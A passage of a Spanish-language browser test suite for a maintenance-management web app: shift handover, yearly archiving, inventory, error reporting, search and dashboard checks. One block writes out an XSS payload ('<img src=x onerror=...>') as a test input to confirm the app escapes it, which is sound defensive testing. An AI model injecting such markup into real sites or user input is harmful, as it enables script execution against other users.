    // Una fecha escogida a mano no la cambia el repaso de cada minuto
    rc.manual = await p.evaluate(() => { const f = document.getElementById('rc_fecha'); f.value = '2026-11-11'; f.dispatchEvent(new Event('change')); return f.value; });
    await p.clock.fastForward(2 * 60 * 1000);
    rc.manual += ' → ' + await p.evaluate(() => document.getElementById('rc_fecha').value);
    const hoja = fake.hoja(id, 'EntregaTurnoSala');
    const filas = hoja.slice(1).map(f => [f[hoja[0].indexOf('Fecha')], f[hoja[0].indexOf('TurnoNombre')], f[hoja[0].indexOf('EntregadoPor')]].join('/'));
    const rep = fake.hoja(id, 'ReporteCompresores');
    const fechaRc = rep[1] ? rep[1][rep[0].indexOf('Fecha')] : '';
    check('Entrega de turno Zipaquirá 2: propone el turno que termina (hasta 2 h después del cambio), el siguiente si ya se entregó, y cierra el que no se entregó a tiempo',
      propuestas === 'manana 09 | manana 09 | tarde 09 | tarde 09 | noche 09 | noche 09 | tarde 09 | manana 10', propuestas);
    check('Entrega de turno Zipaquirá 2: al guardar la mañana queda lista para la tarde; con la pantalla abierta se pone al día al volver a la app, cada minuto y al guardar; lo escogido a mano se respeta',
      r.abre === 'manana 09' && /\(Mañana, 09\/11\/2026\) guardada\./.test(r.msg1) && r.trasGuardar === 'tarde 09'
      && alVolver === 'tarde 09 → noche 09' && cerrada === 'manana 10'
      && manual.antes === 'noche 09' && /\(Noche, 09\/11\/2026\) guardada\./.test(manual.msg) && manual.despues === 'manana 10'
      && alGuardar.antes === 'manana 10' && /\(Tarde, 10\/11\/2026\) guardada\./.test(alGuardar.msg)
      && filas.join(' | ') === '2026-11-09/Mañana/Operario Mañana | 2026-11-09/Noche/Operario Noche | 2026-11-10/Tarde/Operario Tarde'
      && r.preguntas.length === 0,
      { r, alVolver, cerrada, manual, alGuardar, filas });
    check('Reporte de compresores Zipaquirá 2: la fecha (y el límite del calendario) se pone al día al volver a la app y al guardar; la escogida a mano se respeta; sin errores de JS',
      rc.abre === '2026-11-10 / 2026-11-10' && rc.alVolver === '2026-11-10 / 2026-11-10 → 2026-11-11 / 2026-11-11'
      && rc.guardado.antes === '2026-11-11' && /Reporte guardado correctamente/.test(rc.guardado.msg) && fechaRc === '2026-11-12' && rc.guardado.despues === '2026-11-12'
      && rc.manual === '2026-11-11 → 2026-11-11' && errs.length === 0,
      { rc, fechaRc, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Archivo anual (auditoría D-02): copia un año cerrado al histórico,
    // comprueba la copia y solo entonces lo quita; repetir no duplica; si la
    // copia no se puede comprobar no borra nada; y "Eliminar" con la lista
    // vieja (filas corridas por el archivo) no marca otro reporte.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const HIST = 'HISTORICO_ZIPA_prueba_0123456789';
    const r = await p.evaluate(async HIST => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const avisos = []; window.aviso = (m, t) => avisos.push((t || '') + ':' + m);
      const alertas = []; window.alert = m => alertas.push(String(m));
      window.confirmarAccion = async () => true;
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionAutenticada = true;
      currentUser = { name: 'Ana Admin', email: 'a@x', initials: 'AA' };
      operacionActual = 'zipaquira'; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      document.getElementById('loginOverlay')?.remove();
      const cols = await asegurarHoja(SH.reporteSecadores, REPORTE_SECADORES_COLS);
      const fila = (codigo, fecha) => cols.map(c => ({ Codigo: codigo, Fecha: fecha, Secador: 'S1', Tecnico: 'T', Estado: 'Activo' })[c] ?? '');
      // Años mezclados, como quedan en la hoja: 2023, 2024 (con una fila
      // repetida tal cual), 2025, 2026 y una fila sin fecha.
      await appendHoja(SH.reporteSecadores, [fila('RS-1', '2024-03-01'), fila('RS-2', '2025-01-10'), fila('RS-3', '2024-12-31'),
        fila('RS-3', '2024-12-31'), fila('RS-4', '2026-01-02'), fila('RS-5', '2025-06-30'), fila('RS-6', ''), fila('RS-7', '2023-05-05'), fila('RS-8', '2026-11-19')]);
      _invalidarCacheHoja(SH.reporteSecadores);
      // La lista que tiene en pantalla otra persona, ANTES de archivar.
      allReportesSecadores = await _leerHojaGenerica(SH.reporteSecadores);
      const listaVieja = allReportesSecadores.slice();
      const out = {};
      abrirCapacidadHojas(); await espera(300);
      document.getElementById('archDestino').value = 'https://docs.google.com/spreadsheets/d/' + HIST + '/edit#gid=0';
      await revisarArchivoAnual();
      out.lista = [...document.querySelectorAll('#archLista tbody tr')].map(tr => [...tr.children].slice(0, 3).map(td => td.textContent.trim()).join('|'));
      // Una copia anterior que se cortó: una fila de 2024 ya está en el histórico.
      await fetch(SHEETS_API + '/v4/spreadsheets/' + HIST + ':batchUpdate', { method: 'POST', headers: { Authorization: 'Bearer x', 'Content-Type': 'application/json' },
        body: JSON.stringify({ requests: [{ addSheet: { properties: { title: 'ReporteSecadores 2024' } } }] }) });
      await fetch(SHEETS_API + '/v4/spreadsheets/' + HIST + '/values/' + encodeURIComponent("'ReporteSecadores 2024'!A1") + '?valueInputOption=RAW', { method: 'PUT',
        headers: { Authorization: 'Bearer x', 'Content-Type': 'application/json' }, body: JSON.stringify({ values: [cols, fila('RS-1', '2024-03-01')] }) });
      // Archivar 2025 y 2024 con los botones de la tabla.
      for (const anio of ['2025', '2024']) {
        const boton = [...document.querySelectorAll('#archLista button')].find(x => x.textContent.includes(anio));
        boton.click(); await espera(400);
      }
      out.avisos = avisos.slice();
      // Si la copia no se puede comprobar (Google no guarda lo que se envía), no se borra nada.
      const fetchReal = window.fetch;
      window.fetch = (url, init) => String(url).includes(HIST) && String(url).includes(':append') ? Promise.resolve(new Response('{}', { status: 200 })) : fetchReal(url, init);
      try { await _archivarAnio(SH.reporteSecadores, 2023, HIST); out.sinComprobar = 'archivó'; } catch (e) { out.sinComprobar = e.message; }
      window.fetch = fetchReal;
      // Otra persona elimina RS-8 con la lista de antes: su fila ya se corrió.
      allReportesSecadores = listaVieja;
      await eliminarReporteSecador('RS-8');
      out.alertas = alertas.slice();
      out.libros = { origen: GOOGLE_CONFIG.spreadsheetId };
      return out;
    }, HIST);
    const codigos = filas => filas.slice(1).map(f => f[0] + (f.includes('Eliminada') ? '(eliminada)' : ''));
    const origen = fake.hoja(r.libros.origen, 'ReporteSecadores');
    const iCod = origen[0].indexOf('Codigo'), iFecha = origen[0].indexOf('Fecha');
    const deOrigen = origen.slice(1).map(f => f[iCod] + (f.includes('Eliminada') ? '*' : ''));
    const h25 = fake.hoja(HIST, 'ReporteSecadores 2025').slice(1).map(f => f[iCod]);
    const h24 = fake.hoja(HIST, 'ReporteSecadores 2024').slice(1).map(f => f[iCod]);
    const registro = fake.hoja(r.libros.origen, 'ArchivoAnual');
    check('Archivo anual (D-02): lista solo los años cerrados por pestaña con cuántas filas tiene cada uno',
      JSON.stringify(r.lista) === JSON.stringify(['Reporte de secadores|2023|1', 'Reporte de secadores|2024|3', 'Reporte de secadores|2025|2']), r.lista);
    check('Archivo anual (D-02): 2025 y 2024 pasan al histórico (cada año en su pestaña, la fila repetida dos veces, sin duplicar lo que ya estaba) y salen de la hoja; lo demás queda en su orden; queda constancia',
      JSON.stringify(h25) === JSON.stringify(['RS-2', 'RS-5']) && JSON.stringify(h24.slice().sort()) === JSON.stringify(['RS-1', 'RS-3', 'RS-3'])
      && JSON.stringify(deOrigen) === JSON.stringify(['RS-4', 'RS-6', 'RS-7', 'RS-8'])
      && registro.length === 3 && registro[1].includes('2025') && registro[1].includes('2') && registro[1].includes(HIST) && registro[2].includes('3')
      && r.avisos.filter(a => a.startsWith('exito:')).length === 2,
      { h25, h24, deOrigen, registro, avisos: r.avisos, codigos: codigos(origen).length });
    check('Archivo anual (D-02): si la copia no se puede comprobar, no borra nada; y "Eliminar" con la lista de antes del archivo avisa en vez de marcar otro reporte',
      /no se pudo comprobar la copia/.test(r.sinComprobar) && deOrigen.includes('RS-7') && !deOrigen.some(c => c.endsWith('*'))
      && r.alertas.some(a => /la hoja cambió/.test(a)) && errs.length === 0,
      { sinComprobar: r.sinComprobar, alertas: r.alertas, deOrigen, errs: errs.slice(0, 2) });
    await ctx.close();
  }
  {
    // Salida directa a la Hoja de Vida: una pieza pequeña se descuenta del
    // inventario con destino al equipo, sin orden. Queda en el historial de
    // la Hoja de Vida y del Histórico por Equipo, y el Dashboard la suma al
    // gasto (una sola vez: las salidas de las órdenes no se cuentan aparte).
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const invId = await p.evaluate(() => _invSpreadsheetId('zipaquira'));
    const hoy = await p.evaluate(() => _isoLocal(new Date()));
    fake.crear(invId, 'Productos', [['Código', 'Nombre', 'Unidad', 'Grupo', 'Stock Mínimo', 'Fecha Creación', 'Precio Unitario', 'Tipo'],
      ['EMP-1', 'EMPAQUE DE TAPA', 'und', 'General', '0', 't', '1000', 'Repuestos'],
      ['GRA-1', 'GRASA', 'kg', 'General', '0', 't', '500', 'Insumos']]);
    fake.crear(invId, 'Movimientos', [['Código', 'Fecha', 'Tipo', 'Cantidad', 'Usuario', 'Timestamp', 'Responsable', 'Equipo Destino', 'Observaciones', 'Stock Resultante', 'PrecioUnitario', 'TipoDocumento', 'NumeroDocumento'],
      ['EMP-1', '2026-01-05', 'INGRESO', '2', 'u', 't', 'Compras', '', '', '2', '1000', 'Factura', 'F-1'],
      ['EMP-1', '2026-02-05', 'INGRESO', '5', 'u', 't', 'Compras', '', '', '7', '1500', '', ''],
      ['GRA-1', '2026-01-05', 'INGRESO', '10', 'u', 't', 'Compras', '', '', '10', '500', '', ''],
      // La salida de una orden: su costo va en la orden, no se cuenta otra vez.
      ['EMP-1', '2026-03-01', 'SALIDA', '1', 'u', 't', 'OT-9', 'CB1', 'Salida automática por cierre de orden de trabajo', '6', '', '', '']]);
    fake.crear(invId, 'Config', [['clave'], ['']]);
    const r = await p.evaluate(async hoy => {
      await _cargarGraficas(); // Chart.js se pide bajo demanda (auditoría R-02): aquí se revisan las gráficas
      const espera = ms => new Promise(x => setTimeout(x, ms));
      window.alert = () => {};
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira'; operacionAutenticada = true;
      currentUser = { name: 'Ana Prueba', email: 'ana@x' };
      document.getElementById('loginOverlay')?.remove();
      allOrdenes = [{ id: 'O9', NumeroOrden: 'OT-9', Title: 'Cambio de empaque', Equipo: 'CB1', Estado: 'Cerrada', TipoMantenimiento: 'Correctivo',
        FechaCierre: '2026-03-01', FechaInicio: '2026-03-01', CostoReal: 1000, EjecutadoPor: 'Luis',
        repuestos: [{ codigo: 'EMP-1', nombre: 'EMPAQUE DE TAPA', cantidad: 1, costoUnitario: 1000 }], insumos: [], servicios: [], tareas: [] }];
      const out = {};
      abrirInventario('zipaquira'); await espera(400);
      invMostrarSubTab('movimiento'); await espera(200);
      const tipo = document.getElementById('invm_tipo'), grupo = document.getElementById('invm_grupoHojaVida');
      tipo.value = 'INGRESO'; tipo.dispatchEvent(new Event('change'));
      out.conIngreso = getComputedStyle(grupo).display;
      tipo.value = 'SALIDA'; tipo.dispatchEvent(new Event('change'));
      out.conSalida = getComputedStyle(grupo).display;
      const llenar = (codigo, cantidad, equipo, obs) => {
        document.getElementById('invm_codigo').value = codigo; document.getElementById('invm_cantidad').value = cantidad;
        document.getElementById('invm_fecha').value = hoy; document.getElementById('invm_responsable').value = 'Pedro Técnico';
        document.getElementById('invm_equipo').value = equipo; document.getElementById('invm_obs').value = obs;
        document.getElementById('invm_hojaVida').checked = true;
      };
      // Un envío a otra sede no va a una Hoja de Vida.
      llenar('EMP-1', '1', 'SEDE SOACHA', '');
      await invRegistrarMovimiento();
      out.aSede = document.getElementById('invMsg').textContent.trim();
      // 3 empaques: 1 del lote de $1.000 y 2 del de $1.500 → $4.000 ($1.333,33 c/u).
      llenar('EMP-1', '3', 'CB1', 'Fuga en la tapa');
      await invRegistrarMovimiento();
      out.msg = document.getElementById('invMsg').textContent.trim();
      out.casillaDespues = document.getElementById('invm_hojaVida').checked;
      // Alguien mira los cambios sin orden entre una salida y otra: la segunda tiene que aparecer igual.
      out.entreSalidas = (await _cambiosDirectosHVD('zipaquira')).length;
      // Grasa (insumo), 2 kg → $1.000.
      tipo.value = 'SALIDA'; tipo.dispatchEvent(new Event('change'));
      llenar('GRA-1', '2', 'CB1', '');
      await invRegistrarMovimiento();
      out.stock = (await obtenerStockInventarioDirecto('zipaquira')).map(x => x.codigo + ':' + x.cantidad).join(',');
      // Hoja de Vida de CB1: la orden y los dos cambios sin orden.
      hvdModoActual = 'operacion';
      await hvdSeleccionarEquipo('CB1'); await espera(400);
      out.hvd = [...document.querySelectorAll('#hvdHistorial tbody tr')].map(tr => [...tr.children].map(td => td.textContent.trim()).join(' | '));
      // Histórico por Equipo.
      document.getElementById('histFiltroMes').value = ''; document.getElementById('histFiltroAnio').value = '';
      equipoHistoricoSeleccionado = 'CB1';
      await renderHistoricoEquipoSeleccionado();
      out.histTitulo = document.getElementById('histTituloEquipo').textContent.trim();
      out.histFilas = document.querySelectorAll('#histTablaOrdenes tbody tr').length;
      // Dashboard: sin período, todo junto.
      document.getElementById('dash_mes').value = ''; document.getElementById('dash_anio').value = '';
      await cargarDashboard();
      out.kpiRep = document.getElementById('kpi_costo_rep').textContent;
      out.kpiIns = document.getElementById('kpi_costo_ins').textContent;
      out.kpiSub = document.getElementById('kpi_costo_rep').closest('.kpi-card').querySelector('.kpi-sub').textContent;
      out.porTipo = { labels: window._chartCostoTipo.data.labels, datos: window._chartCostoTipo.data.datasets[0].data };
      out.porEquipo = { labels: window._chartCostoEquipo.data.labels, rep: window._chartCostoEquipo.data.datasets[0].data, ins: window._chartCostoEquipo.data.datasets[1].data };
      // Actividad reciente del inventario: la marca.
      out.actividad = [...document.querySelectorAll('#invActividadReciente .inv-badge')].map(x => x.textContent).filter(t => t === 'Hoja de Vida').length;
      return out;
    }, hoy);
    const movs = fake.hoja(invId, 'Movimientos').slice(5);
    check('Salida directa a la Hoja de Vida: la casilla sale solo con Salida; un envío a otra sede no se acepta; se descuenta con destino al equipo y guarda su costo (FIFO) y el documento',
      r.conIngreso === 'none' && r.conSalida !== 'none' && /otra sede no va a una Hoja de Vida/.test(r.aSede)
      && /Quedó en la Hoja de Vida de CB1/.test(r.msg) && !r.casillaDespues
      && movs.length === 2 && movs[0][2] === 'SALIDA' && movs[0][7] === 'CB1' && movs[0][6] === 'Pedro Técnico' && movs[0][10] === '1333.333333' && movs[0][11] === 'Hoja de Vida'
      && movs[1][10] === '500' && r.stock === 'EMP-1:3,GRA-1:8' && r.entreSalidas === 1,
      { conIngreso: r.conIngreso, conSalida: r.conSalida, aSede: r.aSede, msg: r.msg, movs, stock: r.stock });
    check('Salida directa a la Hoja de Vida: queda en el historial de la Hoja de Vida (con la orden, del más reciente al más antiguo) y en el Histórico por Equipo',
      r.hvd.length === 3 && /Cambio de repuesto sin orden: EMPAQUE DE TAPA × 3 — Fuga en la tapa/.test(r.hvd.join('\n'))
      && /Cambio de insumo sin orden: GRASA × 2/.test(r.hvd.join('\n')) && /Sin orden$/.test(r.hvd[0]) && /Cambio de empaque/.test(r.hvd[2])
      && /\$\s?4\.000/.test(r.hvd.join('\n'))
      && /1 orden\(es\) y 2 cambio\(s\) sin orden/.test(r.histTitulo) && r.histFilas === 3,
      { hvd: r.hvd, histTitulo: r.histTitulo, histFilas: r.histFilas });
    check('Salida directa a la Hoja de Vida: el Dashboard la suma al gasto (repuesto e insumo por separado, en "Sin orden" y en el equipo) sin contar otra vez la salida de la orden; el inventario la marca',
      /5\.000/.test(r.kpiRep) && /1\.000/.test(r.kpiIns) && /cerradas y sin orden/.test(r.kpiSub)
      && r.porTipo.labels.at(-1) === 'Sin orden' && r.porTipo.datos.at(-1) === 5000 && r.porTipo.datos[1] === 1000
      && JSON.stringify(r.porEquipo) === JSON.stringify({ labels: ['CB1'], rep: [5000], ins: [1000] })
      && r.actividad === 2 && errs.length === 0,
      { kpiRep: r.kpiRep, kpiIns: r.kpiIns, kpiSub: r.kpiSub, porTipo: r.porTipo, porEquipo: r.porEquipo, actividad: r.actividad, errs: errs.slice(0, 3) });
    await ctx.close();
  }
  {
    // M-04: lo que falla sin romper la pantalla no pasa en silencio: se manda
    // al proxy (/error), una vez por mensaje y como mucho 20 por apertura;
    // también los errores que nadie atrapó. Sin sesión no se manda nada.
    const enviados = [];
    const { ctx, p, errs } = await nuevaPagina(b, { '**/error': r => { enviados.push(JSON.parse(r.request().postData() || '{}')); return r.fulfill({ status: 200, contentType: 'application/json', body: '{"ok":true}' }); } });
    const errsAntes = errs.length;
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = {};
      // Sin sesión: queda en la consola, no se manda.
      googleAccessToken = null;
      _reportarError('antes de entrar', new Error('sin sesión'));
      await espera(100);
      googleAccessToken = 'SESS.x';
      // Un lugar real: si el cronograma falla, el texto de la ventana sale general y el error se reporta.
      const original = window._contextoCronogramaAhora;
      window._contextoCronogramaAhora = () => { throw new Error('cronograma dañado'); };
      out.texto = _inicioDatosTurno().linea;
      out.texto2 = _inicioDatosTurno().linea; // el mismo error otra vez: no se repite
      window._contextoCronogramaAhora = original;
      // Una promesa que nadie atrapa.
      Promise.reject(new Error('promesa olvidada'));
      await espera(200);
      // El tope: muchos errores distintos.
      for (let i = 0; i < 30; i++) _reportarError('bucle', new Error('falla ' + i));
      await espera(300);
      return out;
    });
    const donde = enviados.map(e => e.donde);
    check('M-04: un error atrapado se reporta al proxy (una vez por mensaje) y la pantalla sigue; sin sesión no se manda nada',
      r.texto === 'Actividades del turno y reportes de equipos' && r.texto2 === r.texto
      && donde.filter(d => d === 'ventana del cronograma').length === 1 && enviados.find(e => e.donde === 'ventana del cronograma').mensaje === 'cronograma dañado'
      && !donde.includes('antes de entrar') && errsAntes === 0,
      { r, donde, errsAntes });
    check('M-04: también los errores que nadie atrapó, y como mucho 20 por apertura',
      enviados.some(e => e.donde === 'promesa sin atrapar' && e.mensaje === 'promesa olvidada') && enviados.length === 20,
      { total: enviados.length, donde });
    await ctx.close();
  }
  {
    // N-04: el buscador general encuentra órdenes, equipos, productos del
    // inventario y reportes técnicos desde cualquier pantalla. Al abrirse trae
    // el stock y los reportes que falten, y cada resultado lleva a su lugar.
    const fake = sheetsEnMemoria();
    // El inventario contesta con demora, como con señal lenta.
    let invLento = null;
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': async route => {
      if (invLento && route.request().url().includes(invLento)) await new Promise(x => setTimeout(x, 400));
      return fake.route(route);
    } });
    const invId = await p.evaluate(() => _invSpreadsheetId('zipaquira'));
    invLento = invId;
    fake.crear(invId, 'Productos', [['Código', 'Nombre', 'Unidad', 'Grupo', 'Stock Mínimo', 'Fecha Creación', 'Precio Unitario', 'Tipo', 'Ubicacion'],
      ['EMP-1', 'EMPAQUE DE TAPA', 'und', 'General', '0', 't', '1000', 'Repuestos', 'Estante 3']]);
    fake.crear(invId, 'Movimientos', [['Código', 'Fecha', 'Tipo', 'Cantidad', 'Usuario', 'Timestamp', 'Responsable', 'Equipo Destino', 'Observaciones', 'Stock Resultante', 'PrecioUnitario'],
      ['EMP-1', '2026-01-05', 'INGRESO', '4', 'u', 't', 'Compras', '', '', '4', '1000']]);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; operacionActual = 'zipaquira'; operacionAutenticada = true;
      currentUser = { name: 'Ana Prueba', email: 'ana@x' };
      GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira.spreadsheetId;
      document.getElementById('loginOverlay')?.remove();
      const hoy = _isoLocal(new Date());
      const cols = await asegurarHoja(SH.reporteSecadores, REPORTE_SECADORES_COLS);
      const fila = (codigo, secador, tecnico, estado = 'Activo') => cols.map(c => ({ Codigo: codigo, Fecha: hoy, Secador: secador, Tecnico: tecnico, Estado: estado })[c] ?? '');
      await appendHoja(SH.reporteSecadores, [fila('RS-0007', 'SECADOR 2', 'Pedro Gómez'), fila('RS-0008', 'SECADOR 3', 'Pedro Gómez', 'Eliminada')]);
      _invalidarCacheHoja(SH.reporteSecadores);
      allOrdenes = [{ id: 'O77', NumeroOrden: 'OT-77', Title: 'Cambio de rodamiento', Equipo: 'CB1', Estado: 'Pendiente' }];
      const buscar = async q => {
        const inp = document.getElementById('buscarInput');
        inp.value = q; inp.dispatchEvent(new Event('input'));
        await espera(50);
        return [...document.querySelectorAll('#buscarResultados .buscar-item')].map(x => x.textContent.replace(/\s+/g, ' ').trim());
      };
      const out = {};
      abrirBuscadorGlobal();
      out.antes = { productos: _buscarProductos.length, reportes: allReportesSecadores.length };
      // Se escribe antes de que llegue el stock: al llegar, la búsqueda se repite sola.
      out.alEscribir = await buscar('empaque');
      await espera(1200); // el stock y los reportes llegan en segundo plano
      out.alLlegar = [...document.querySelectorAll('#buscarResultados .buscar-item')].length;
      // Un reporte que se acaba de eliminar en pantalla no aparece.
      allReportesSecadores.push({ Codigo: 'RS-0009', Fecha: hoy, Secador: 'SECADOR 4', Tecnico: 'Pedro Gómez', Estado: 'Eliminada' });
      out.orden = await buscar('ot-77');
      out.equipo = await buscar('cb1');
      out.producto = await buscar('empaque');
      out.porCodigo = await buscar('emp-1');
      out.reporte = await buscar('rs-0007');
      out.porTecnico = await buscar('pedro');
      // Un producto lleva a Inventario → Stock, filtrado por su código.
      await buscar('empaque');
      document.querySelector('#buscarResultados .buscar-item[data-tipo="producto"]').click();
      await espera(600);
      out.alProducto = { panel: document.querySelector('.panel.active')?.id, filtro: document.getElementById('invStockBuscar').value,
        filas: [...document.querySelectorAll('#invStockTabla tbody tr, #invStockTabla .inv-fila')].length, cerrado: !document.getElementById('overlayBuscar').classList.contains('abierto') };
      // Un reporte abre su documento.
      abrirBuscadorGlobal(); await buscar('rs-0007');
      document.querySelector('#buscarResultados .buscar-item[data-tipo="reporte"]').click();
      await espera(200);
      out.alReporte = [...document.querySelectorAll('.ventana-fondo span')].map(x => x.textContent).find(t => /RS-0007/.test(t)) || '';
      return out;
    });
    check('N-04: el buscador encuentra órdenes y equipos, y también productos del inventario (por nombre o código, con su stock) y reportes técnicos (por código o técnico, sin los eliminados)',
      r.antes.productos === 0 && r.antes.reportes === 0 && r.alEscribir.length === 0 && r.alLlegar === 1
      && r.orden.some(t => /Orden OT-77/.test(t)) && r.equipo.some(t => /Equipo CB1/.test(t))
      && r.producto.length === 1 && /Producto EMP-1 · EMPAQUE DE TAPA\s?Stock: 4 und — Estante 3/.test(r.producto[0]) && r.porCodigo.length === 1
      && r.reporte.length === 1 && /Reporte RS-0007 · SECADOR 2\s?Reporte de Secador/.test(r.reporte[0])
      && r.porTecnico.length === 1 && /Pedro Gómez/.test(r.porTecnico[0]),
      r);
    check('N-04: un producto lleva al Stock del inventario filtrado por su código, y un reporte abre su documento',
      r.alProducto.panel === 'panel-inventario' && r.alProducto.filtro === 'EMP-1' && r.alProducto.cerrado
      && /Reporte de Secador — RS-0007/.test(r.alReporte) && errs.length === 0,
      { alProducto: r.alProducto, alReporte: r.alReporte, errs: errs.slice(0, 3) });
    await ctx.close();
  }
  {
    // M-06: html`…` escapa cada valor solo; se anida, une listas, no pinta
    // null/undefined/false, sí el 0; html.arg es el de los data-onclick y
    // html.crudo deja pasar HTML fijo de la app. Las vistas que lo usan no
    // ejecutan un nombre preparado con código.
    const { ctx, p, errs } = await nuevaPagina(b);
    const r = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const out = {};
      const malo = '<img src=x onerror="window.__xss=1">"\'&';
      out.valor = String(html`<td title="${malo}">${malo}</td>`);
      out.anidado = String(html`<ul>${['a<b', 'c'].map(x => html`<li>${x}</li>`)}</ul>`);
      out.vacios = String(html`[${null}|${undefined}|${false}|${0}|${NaN}]`);
      out.arg = String(html`<button data-onclick="f(${html.arg('O\'Brien "x"')})">`);
      out.crudo = String(html`<span>${html.crudo('<b>fijo</b>')}</span>`);
      out.enTexto = `<div>${html`<i>${'<x>'}</i>`}</div>`;
      // Vistas que usan html`…`: con una empresa y un equipo con nombre preparado.
      usuarioRol = 'admin'; operacionAutenticada = true; operacionActual = 'antioquia';
      currentUser = { name: 'Ana', email: 'a@x', initials: 'A' };
      document.getElementById('loginOverlay')?.remove();
      _aplicarEquiposEmpresas('antioquia', [{ Empresa: malo, Equipo: malo }, { Empresa: 'Planta Dos', Equipo: 'Bomba' }]);
      showPanel('nueva'); await espera(100);
      const emp = document.getElementById('f_empresa');
      out.empresas = [...emp.options].map(o => o.value);
      emp.value = malo; emp.dispatchEvent(new Event('change'));
      out.equipo = [...document.getElementById('f_equipo').options].map(o => o.textContent);
      out.opciones = (() => { const s = document.createElement('select'); s.innerHTML = _renderOptionsGrupo(_gruposEquiposParaOrden('antioquia')); return [...s.querySelectorAll('optgroup')].map(g => g.label); })();
      abrirEquiposEmpresas();
      out.resumen = document.querySelector('#eqEmpActual td')?.textContent;
      document.getElementById('equiposEmpresasOverlay').remove();
      abrirBuscadorGlobal();
      const inp = document.getElementById('buscarInput'); inp.value = 'onerror'; inp.dispatchEvent(new Event('input'));
      out.buscador = [...document.querySelectorAll('#buscarResultados .buscar-item')].map(x => x.dataset.valor);
      cerrarBuscadorGlobal();
      out.imgs = document.querySelectorAll('img[src="x"]').length;
      await espera(200);
      out.xss = window.__xss || 0;
      return out;
    });
    const malo = '<img src=x onerror="window.__xss=1">"\'&';
    check('M-06: html`…` escapa cada valor (también en atributos), anida, une listas y no pinta null/undefined/false (el 0 sí); html.arg y html.crudo',
      r.valor === '<td title="&lt;img src=x onerror=&quot;window.__xss=1&quot;&gt;&quot;&#39;&amp;">&lt;img src=x onerror=&quot;window.__xss=1&quot;&gt;&quot;&#39;&amp;</td>'
      && r.anidado === '<ul><li>a&lt;b</li><li>c</li></ul>' && r.vacios === '[|||0|]'
      && r.arg === '<button data-onclick="f(&quot;O&#39;Brien \\&quot;x\\&quot;&quot;)">' && r.crudo === '<span><b>fijo</b></span>'
      && r.enTexto === '<div><i>&lt;x&gt;</i></div>',
      r);
    check('M-06: las vistas que usan html`…` muestran un nombre preparado como texto (orden nueva, opciones, resumen, buscador) y no ejecutan nada',
      r.empresas.includes(malo) && r.equipo.includes(malo) && r.opciones.includes(malo) && r.resumen === malo
      && r.buscador.some(v => v === malo + ' · ' + malo) && r.imgs === 0 && r.xss === 0 && errs.length === 0,
      { empresas: r.empresas, equipo: r.equipo, opciones: r.opciones, resumen: r.resumen, buscador: r.buscador, imgs: r.imgs, xss: r.xss, errs: errs.slice(0, 3) });
    await ctx.close();
  }
  {
    // M-03: las piezas que calculan sin tocar la pantalla se prueban solas.
    const { ctx, p, errs } = await nuevaPagina(b);
    const r = await p.evaluate(() => {
      const m = (c, u) => ({ codigo: 'X', nombre: 'n', cantidad: c, costoUnitario: u });
      const ordenes = [
        { Estado: 'Cerrada', TipoMantenimiento: 'Correctivo', Prioridad: 'Alta', Equipo: 'CB1', repuestos: [m(2, 1000)], insumos: [m(1, 300)], servicios: [m(1, 5000)] },
        { Estado: 'Cerrada', TipoMantenimiento: 'Preventivo', Prioridad: 'Baja', Equipo: ' CB2 ', repuestos: [{ cantidad: 1, costoUnit: 700 }] },
        { Estado: 'Pendiente', TipoMantenimiento: 'Mejora', Prioridad: 'Urgente', Equipo: 'CB3', repuestos: [m(1, 99999)] },
        { Estado: 'En ejecución', Prioridad: 'Urgente', Equipo: 'CB1' },
        { Estado: 'Cerrada', TipoMantenimiento: 'Correctivo', Prioridad: 'Media', Equipo: '' },
      ];
      const directos = [{ equipo: 'CB1', costo: 4000, tipoProducto: 'Repuestos' }, { equipo: 'CB9', costo: 1000, tipoProducto: 'Insumos' }];
      const d = _calcularDashboard(ordenes, directos);
      const sinDirectos = _calcularDashboard(ordenes, []);
      return {
        d: { total: d.total, pend: d.pend, cerradas: d.cerradas, urgentes: d.urgentes, costoRep: d.costoRep, costoIns: d.costoIns, costoServ: d.costoServ,
          hayDirectos: d.hayDirectos, tipos: d.tiposCosto, porTipo: d.costoPorTipo, equipos: d.equipos.map(x => [x.eq, x.rep, x.ins, x.serv, x.total]) },
        sinDirectos: { tipos: sinDirectos.tiposCosto, hayDirectos: sinDirectos.hayDirectos },
        suma: _sumaCostos([m(2, 1.5), { cantidad: '3', costoUnit: '2' }, {}]),
        fechas: _fechasInformeCronograma('2026-01-30', '2026-02-02'),
        fechasTope: _fechasInformeCronograma('2026-01-01', '2026-12-31').length,
        materiales: _filasMaterialesOrden('OT-1', [{ codigo: 'F', nombre: 'Filtro', cantidad: '2', costoUnitario: '1500' }, { nombre: '  ' }, { nombre: 'Grasa', cantidad: 1, costoUnit: 900, unidades: 'kg' }]),
      };
    });
    check('M-03: _calcularDashboard da los indicadores, los costos (solo cerradas, más lo cambiado sin orden), el costo por tipo con "Sin orden" y el costo por equipo de mayor a menor',
      JSON.stringify(r.d) === JSON.stringify({ total: 5, pend: 2, cerradas: 3, urgentes: 2, costoRep: 6700, costoIns: 1300, costoServ: 5000, hayDirectos: true,
        tipos: ['Preventivo', 'Correctivo', 'Predictivo', 'Mejora', 'Sin orden'], porTipo: [700, 7300, 0, 0, 5000],
        equipos: [['CB1', 6000, 300, 5000, 11300], ['CB9', 0, 1000, 0, 1000], ['CB2', 700, 0, 0, 700]] })
      && JSON.stringify(r.sinDirectos) === JSON.stringify({ tipos: ['Preventivo', 'Correctivo', 'Predictivo', 'Mejora'], hayDirectos: false }),
      r);
